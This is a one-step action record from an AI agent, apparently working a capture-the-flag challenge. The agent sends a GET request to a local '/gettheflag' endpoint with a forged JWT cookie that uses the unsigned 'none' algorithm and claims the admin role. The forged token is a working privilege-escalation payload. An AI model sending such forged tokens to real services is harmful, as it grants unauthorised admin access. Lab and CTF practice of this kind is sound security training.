# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~1s, 期望响应含flag字符串；否则切路径侦查","directly_call_identifier":"admin_token_get_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.","https":"auto","method":"GET","redirect-times":"0","show-request":"yes","timeout":"10","url":"http://127.0.0.1:5003/gettheflag"},"next_movements":[{"content":"携带伪造admin token访问 /gettheflag 获取flag，并用原始user token对照验证","id":"admin_get_flag_request","op":"add"}],"server_name":""}
```

